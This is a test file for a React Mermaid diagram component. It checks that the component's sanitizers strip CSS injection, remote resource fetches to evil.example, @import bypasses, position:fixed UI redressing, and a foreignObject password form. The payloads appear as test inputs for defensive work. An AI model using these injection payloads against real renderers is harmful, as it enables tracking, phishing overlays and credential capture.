// @vitest-environment jsdom
import { act, Suspense } from "react";
import { createRoot } from "react-dom/client";
import { afterEach, beforeEach, describe, expect, it, vi } from "vite-plus/test";

// Vitest's module runner chokes on khroma's extensionless directory import under mermaid.core.mjs;
// load Mermaid's own bundled ESM build so the test runs the real parser, directives, and renderer.
vi.mock("mermaid", async () => {
  const specifier = "mermaid/dist/mermaid.esm.mjs";
  return (await import(/* @vite-ignore */ specifier)) as typeof import("mermaid");
});

import { MermaidDiagram, sanitizeMermaidCss, sanitizeMermaidSvg } from "./MermaidDiagram";

const noop = () => undefined;

beforeEach(() => {
  vi.stubGlobal("IS_REACT_ACT_ENVIRONMENT", true);
  // jsdom does not implement SVG text geometry; Mermaid queries both during layout.
  const svgProto = SVGElement.prototype as unknown as {
    getBBox?: () => { x: number; y: number; width: number; height: number };
    getComputedTextLength?: () => number;
  };
  svgProto.getBBox = () => ({ x: 0, y: 0, width: 100, height: 20 });
  svgProto.getComputedTextLength = () => 50;
});

afterEach(() => {
  vi.unstubAllGlobals();
  document.body.innerHTML = "";
});

async function renderDiagram(source: string): Promise<{
  readonly html: string;
  readonly layoutStyles: ReadonlyArray<string>;
}> {
  const layoutStyles: string[] = [];
  const observer = new MutationObserver((records) => {
    for (const record of records) {
      for (const node of record.addedNodes) {
        if (!(node instanceof Element)) continue;
        if (node.tagName.toLowerCase() === "style" && node.textContent) {
          layoutStyles.push(node.textContent);
        }
        for (const style of node.querySelectorAll("style")) {
          if (style.textContent) layoutStyles.push(style.textContent);
        }
      }
    }
  });
  observer.observe(document.body, { childList: true, subtree: true });

  const container = document.createElement("div");
  document.body.appendChild(container);
  const root = createRoot(container);
  try {
    await act(async () => {
      root.render(
        <Suspense fallback={<div data-testid="loading">loading</div>}>
          <MermaidDiagram source={source} theme="light" onExpand={noop} />
        </Suspense>,
      );
    });
    // Wait for Mermaid's async dynamic chunk import + render promise to settle.
    for (let attempt = 0; attempt < 40; attempt += 1) {
      if (container.querySelector("svg") || container.textContent?.includes("Could not render")) {
        break;
      }
      await act(async () => {
        await new Promise((resolve) => setTimeout(resolve, 25));
      });
    }
    return { html: container.innerHTML, layoutStyles };
  } finally {
    observer.disconnect();
    act(() => root.unmount());
    container.remove();
  }
}

describe("MermaidDiagram security", () => {
  it("renders a normal flowchart with its SVG and labels intact", async () => {
    const { html } = await renderDiagram("graph TD\nA[Start] --> B[End]");
    expect(html).toContain("<svg");
    expect(html).toContain("Start");
    expect(html).toContain("End");
  });

  it("blocks CSS injection via fontFamily init directive (escaped url and remote fetch)", async () => {
    const { html, layoutStyles } = await renderDiagram(
      '%%{init: {"fontFamily": "sans-serif; background: \\\\75rl(https://evil.example/escaped.png)"}}%%\ngraph TD\nA-->B',
    );
    expect(html).toContain("<svg");
    expect(html).not.toContain("evil.example");
    expect(layoutStyles.join("\n")).not.toContain("evil.example");
  });

  it("blocks CSS injection via YAML frontmatter fontFamily (image-set remote fetch)", async () => {
    const { html, layoutStyles } = await renderDiagram(
      [
        "---",
        "config:",
        "  fontFamily: \"sans-serif; background-image: image-set('https://evil.example/frontmatter.png' 1x)\"",
        "---",
        "graph TD",
        "A-->B",
      ].join("\n"),
    );
    expect(html).toContain("<svg");
    expect(html).not.toContain("evil.example");
    expect(html).not.toMatch(/image-set/i);
    expect(layoutStyles.join("\n")).not.toContain("evil.example");
  });

  it("blocks full-window UI redressing via fontFamily or flowchart style position:fixed", async () => {
    const viaDirective = await renderDiagram(
      '%%{init: {"fontFamily": "sans-serif; position: fixed; inset: 0; z-index: 999999"}}%%\ngraph TD\nA-->B',
    );
    expect(viaDirective.html).toContain("<svg");
    expect(viaDirective.html).not.toMatch(/position\s*:\s*fixed/i);

    const viaStyle = await renderDiagram(
      "graph TD\nA-->B\nstyle A position:fixed,inset:0,z-index:9999",
    );
    expect(viaStyle.html).toContain("<svg");
    expect(viaStyle.html).not.toMatch(/position\s*:\s*fixed/i);
  });

  it("strips CSS escape, image-set, @import, and interactive HTML tricks while keeping local markers", () => {
    const clean = sanitizeMermaidSvg(
      [
        '<svg xmlns="http://www.w3.org/2000/svg">',
        "<style>",
        "@\\69mport 'https://evil.example/a.css';",
        ".a { background: \\75rl(https://evil.example/b.png); }",
        ".b { background: u/*x*/rl(https://evil.example/c.png); }",
        ".c { background-image: image-set('https://evil.example/d.png' 1x); }",
        ".d { background-image: -webkit-image-set(url('https://evil.example/e.png') 1x); }",
        ".e { background-image: cross-fade(url('https://evil.example/f.png'), url('https://evil.example/g.png')); }",
        ".f { marker-end: url(#arrow-1); position: fixed; }",
        "</style>",
        '<path style="background: \\75rl(https://evil.example/inline.png); marker-end: url(#arrow-2)" />',
        '<foreignObject><form action="https://evil.example"><input name="pw" /><button>Go</button></form><span>ok</span></foreignObject>',
        "</svg>",
      ].join(""),
    );
    expect(clean).not.toContain("evil.example");
    expect(clean).not.toMatch(/@import/i);
    expect(clean).not.toMatch(/image-set|cross-fade/i);
    expect(clean).not.toMatch(/position\s*:\s*fixed/i);
    expect(clean).not.toMatch(/<(?:form|input|button)\b/i);
    expect(clean).toContain("url(#arrow-1)");
    expect(clean).toContain("url(#arrow-2)");
    expect(clean).toContain("<span>ok</span>");
  });

  it("finds an import that taking out another one puts together", () => {
    const clean = sanitizeMermaidCss(
      '@imp@import "x";ort "https://evil.example/a.css"; .a { fill: red }',
    );
    expect(clean).not.toContain("evil.example");
    expect(clean).toContain(".a { fill: red }");
  });

  it("keeps a diagram's box inside the diagram however the position is written", () => {
    for (const value of ["fixed", "FIXED !important", "var(--p)", "sticky", "-webkit-sticky"])
      expect(sanitizeMermaidCss(`.a{position:${value};fill:red}`)).toBe(
        ".a{position: static;fill:red}",
      );
    const plain =
      ".a{position:absolute;top:0}.b{position: relative !important}.c{background-position:left}";
    expect(sanitizeMermaidCss(plain)).toBe(plain);
  });
});
